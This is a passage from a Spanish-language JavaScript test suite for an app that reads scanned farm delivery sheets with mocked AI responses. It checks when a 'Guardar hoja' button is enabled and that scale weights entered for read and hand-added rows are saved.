      return Promise.resolve({
        ok: true, id_lectura: 'LEC-CD', codigo: 'HTORO-v9', campos: camposConDuda,
        cabecera: { fecha: '2026-12-25', agricultor: '42', numero_hoja: '1', sigue: 'NO' },
        filas_tachadas: [], avisos: [], agricultores: {}, sin_ia: false
      });
    }
    return Promise.resolve({ ok: true });
  });
  await domConDuda.SLLeerHoja.leerImageData({ width: 100, height: 100, data: new Uint8ClampedArray(16) });
  const btnCD = domConDuda.document.getElementById('btnLhGuardarHoja');
  assert.strictEqual(btnCD.disabled, true, 'Hoja con dudas debe mantener Guardar hoja apagado');
  const inpD = domConDuda.document.getElementById('lhRevDudas').findAll(n => n.getAttribute && n.getAttribute('data-duda-id') === 'f1c1')[0];
  inpD.value = '25'; inpD.dispatchEvent('input');
  assert.strictEqual(btnCD.disabled, false, 'Al revisar la última duda Guardar hoja debe encenderse');

  // c) sin_ia vía leerImageData -> encendido nada más leerla
  const domSinIa = prepararDomR3((fn) => {
    if (fn === 'apiLeerHoja') {
      return Promise.resolve({
        ok: true, id_lectura: 'LEC-SIA', codigo: 'HTORO-v9',
        campos: { f1c1: { a: '', b: '', p: '', d: true } },
        cabecera: { fecha: '', agricultor: '', numero_hoja: '1', sigue: 'NO' },
        filas_tachadas: [], avisos: ['IA apagada'], agricultores: {}, sin_ia: true
      });
    }
    return Promise.resolve({ ok: true });
  });
  await domSinIa.SLLeerHoja.leerImageData({ width: 100, height: 100, data: new Uint8ClampedArray(16) });
  assert.strictEqual(domSinIa.document.getElementById('btnLhGuardarHoja').disabled, false, 'En modo sin_ia Guardar hoja debe quedar encendido');

  // d) Varias hojas vía leerArchivos -> encendido en la 1ª y también en la 2ª tras guardar la 1ª
  let seqL = 0;
  const domVarias = prepararDomR3((fn) => {
    if (fn === 'apiLeerHoja') {
      seqL++;
      return Promise.resolve({
        ok: true, id_lectura: 'LEC-V-' + seqL, codigo: 'HTORO-v9', campos: camposSinDudas,
        cabecera: { fecha: '2026-12-25', agricultor: '42', numero_hoja: String(seqL), sigue: 'NO' },
        filas_tachadas: [], avisos: [], agricultores: {}, sin_ia: false
      });
    }
    if (fn === 'apiConfirmarHoja') return Promise.resolve({ ok: true, id_hoja: 'H-V' });
    return Promise.resolve([]);
  });
  await domVarias.SLLeerHoja.leerArchivos([
    { name: 'h1.jpg', type: 'image/jpeg', size: 100, lastModified: 1 },
    { name: 'h2.jpg', type: 'image/jpeg', size: 200, lastModified: 2 }
  ]);
  const btnV = domVarias.document.getElementById('btnLhGuardarHoja');
  assert.strictEqual(btnV.disabled, false, 'En lote de varias hojas, Guardar hoja debe estar encendido en la 1ª');
  await domVarias.SLLeerHoja.confirmarHojaActual(true);
  assert.strictEqual(btnV.disabled, false, 'Tras guardar la 1ª hoja, Guardar hoja debe estar encendido también en la 2ª');

  // e) Guardado con avisos (HOJA_CON_AVISOS) y guardado con error -> vuelve a encenderse
  let modoGuardar = 'avisos';
  const domErr = prepararDomR3((fn) => {
    if (fn === 'apiLeerHoja') {
      return Promise.resolve({
        ok: true, id_lectura: 'LEC-ERR', codigo: 'HTORO-v9', campos: camposSinDudas,
        cabecera: { fecha: '2026-12-25', agricultor: '42', numero_hoja: '1', sigue: 'NO' },
        filas_tachadas: [], avisos: [], agricultores: {}, sin_ia: false
      });
    }
    if (fn === 'apiConfirmarHoja') {
      if (modoGuardar === 'avisos') return Promise.resolve({ success: false, errorCode: 'HOJA_CON_AVISOS', avisos: ['Aviso de prueba'] });
      return Promise.reject(new Error('Fallo de red temporal'));
    }
    return Promise.resolve([]);
  });
  await domErr.SLLeerHoja.leerImageData({ width: 100, height: 100, data: new Uint8ClampedArray(16) });
  const btnE = domErr.document.getElementById('btnLhGuardarHoja');
  assert.strictEqual(btnE.disabled, false);
  await domErr.SLLeerHoja.confirmarHojaActual(false);
  assert.strictEqual(btnE.disabled, false, 'Tras HOJA_CON_AVISOS el botón debe volver a encenderse');
  modoGuardar = 'error';
  await domErr.SLLeerHoja.confirmarHojaActual(true);
  assert.strictEqual(btnE.disabled, false, 'Tras error al guardar el botón debe volver a encenderse');
});

// 33. Ronda 3 P2: Báscula no vista en la hoja de carga (fila leída y fila añadida a mano)
runTest('33. Ronda 3 (P2): en CARGA-H-v8 BÁSCULA KG (acumulada) aparece siempre con su id f<fila>c47 y se guarda', async () => {
  const PLANTILLAS = cargarPlantillasRealesLector();
  const { env, svc } = crearServicioPrueba({
    urlFetchApp: {
      fetchAll: () => {
        const camposIa = [
          { id: 'cab0', valor: '2', seguro: true, tachado: false }, { id: 'cab1', valor: '5', seguro: true, tachado: false },
          { id: 'cab2', valor: '1', seguro: true, tachado: false }, { id: 'cab3', valor: '2', seguro: true, tachado: false },
          { id: 'cab4', valor: '1', seguro: true, tachado: false }, { id: 'f1c3', valor: '24', seguro: true, tachado: false },
          { id: 'f1c4', valor: '42', seguro: true, tachado: false }, { id: 'f1c5', valor: '22/12', seguro: true, tachado: false }
        ];
        return [crearRespAnthropic(camposIa), crearRespAnthropic(camposIa)];
      }
    },
    agricultores: [{ numero: '42', nombre: 'Finca 42', activo: true }]
  });

  const dom = crearDomLeerHoja({
    SLBridge: {
      call(fn, a, b, c) {
        if (fn === 'apiLeerHoja') return Promise.resolve(conContextoDePrueba_('EncR3P2', 'ENCARGADO', () => svc.leerHoja(a)));
        if (fn === 'apiConfirmarHoja') return Promise.resolve(conContextoDePrueba_('EncR3P2', 'ENCARGADO', () => svc.confirmarHoja(a, b, c)));
        return Promise.resolve([]);
      }
    }
  });
  dom.sandbox.window.PLANTILLAS_HOJAS = PLANTILLAS;
  dom.sandbox.window.jsQR = () => null;
  dom.sandbox.window.LectorHojas = {
    VERSION: 3, K: 3,
    leer() {
      return {
        ok: true, codigo: 'CARGA-H-v8',
        filas: [{ fila: 1, producto: '1', pale: '', x: ['EURO', 'ROSA'] }],
        recortes: [
          { id: 'cab0', tipo: 'digito', campo: 'fecha', posicion: 0, r: [0, 0, 1, 1] },
          { id: 'cab1', tipo: 'digito', campo: 'fecha', posicion: 1, r: [0, 0, 1, 1] },
          { id: 'cab2', tipo: 'digito', campo: 'fecha', posicion: 2, r: [0, 0, 1, 1] },
          { id: 'cab3', tipo: 'digito', campo: 'fecha', posicion: 3, r: [0, 0, 1, 1] },
          { id: 'cab4', tipo: 'digito', campo: 'hoja', posicion: 0, r: [0, 0, 1, 1] },
          { id: 'f1c3', tipo: 'cajas', fila: 1, columna: 'CAJAS', r: [0, 0, 1, 1] },
          { id: 'f1c4', tipo: 'agricultor', fila: 1, columna: 'AGRI- CULTOR Nº', r: [0, 0, 1, 1] },
          { id: 'f1c5', tipo: 'fecha', fila: 1, columna: 'FECHA ENTRADA DÍA/MES', r: [0, 0, 1, 1] }
        ],
        avisos: [], hoja: { width: 100, height: 100, data: new Uint8ClampedArray(16) }
      };
    },
    componerLaminas: () => [{ ancho: 1500, alto: 400, celdas: [] }]
  };

  await dom.SLLeerHoja.leerImageData({ width: 100, height: 100, data: new Uint8ClampedArray(16) });
  assert.strictEqual(dom.document.getElementById('btnLhGuardarHoja').disabled, false);

  // Báscula no vista por el lector aparece con su id real f1c47 y se escribe
  const inpBascula = dom.document.getElementById('lhResFilas').findAll(n => n.getAttribute && n.getAttribute('data-campo-id') === 'f1c47')[0];
  assert.ok(inpBascula, 'Debe mostrarse BÁSCULA KG (acumulada) con id f1c47 aunque el lector no viera tinta');
  inpBascula.value = '840';
  inpBascula.dispatchEvent('input');

  // También en fila añadida a mano de CARGA-H-v8 aparece #lhAnadirKilos y se guarda
  assert.strictEqual(dom.document.getElementById('lhAnadirKilos').classList.contains('sl-hidden'), false);
  dom.document.getElementById('lhAnadirProd').value = '2';
  dom.document.getElementById('lhAnadirCol').value = 'CAJAS';
  dom.document.getElementById('lhAnadirCajas').value = '12';
  dom.document.getElementById('lhAnadirKilos').value = '510';
  dom.document.getElementById('lhAnadirAgricultor').value = '42';
  dom.document.getElementById('lhAnadirFechaEntrada').value = '22/12';
  dom.document.getElementById('btnLhConfirmarAnadir').click();

  const rSave = await dom.SLLeerHoja.confirmarHojaActual(true);
  assert.strictEqual(rSave.ok, true);
  const lineas = env.repo.getHojasLineas();
  assert.strictEqual(lineas.length, 2);
  assert.strictEqual(lineas[0].kilos, 840, 'Báscula escrita en fila leída debe guardarse en HOJAS_LINEAS.kilos');
  assert.strictEqual(lineas[1].kilos, 510, 'Báscula escrita en fila manual debe guardarse en HOJAS_LINEAS.kilos');
});

// ============================================================================
// Runner
// ============================================================================
(async function main() {
  console.log('================================================================');
  console.log(' TEST SUITE T-089 — CLAUDE LEE LA HOJA');
  console.log('================================================================\n');

  for (const item of queue) {
    try {
      await item.fn();
      passed++;
      console.log(`  ✅ [PASS] ${item.nombre}`);
    } catch (err) {
      failed++;
      console.error(`  ❌ [FAIL] ${item.nombre}`);
      console.error(`     Error: ${err && err.stack ? err.stack : err}`);
    }
  }

  console.log('\n================================================================');
  console.log(` RESULTADOS SUITE T-089: ${passed} SUPERADAS | ${failed} FALLIDAS`);
  console.log('================================================================\n');

  if (failed > 0) process.exit(1);
})();
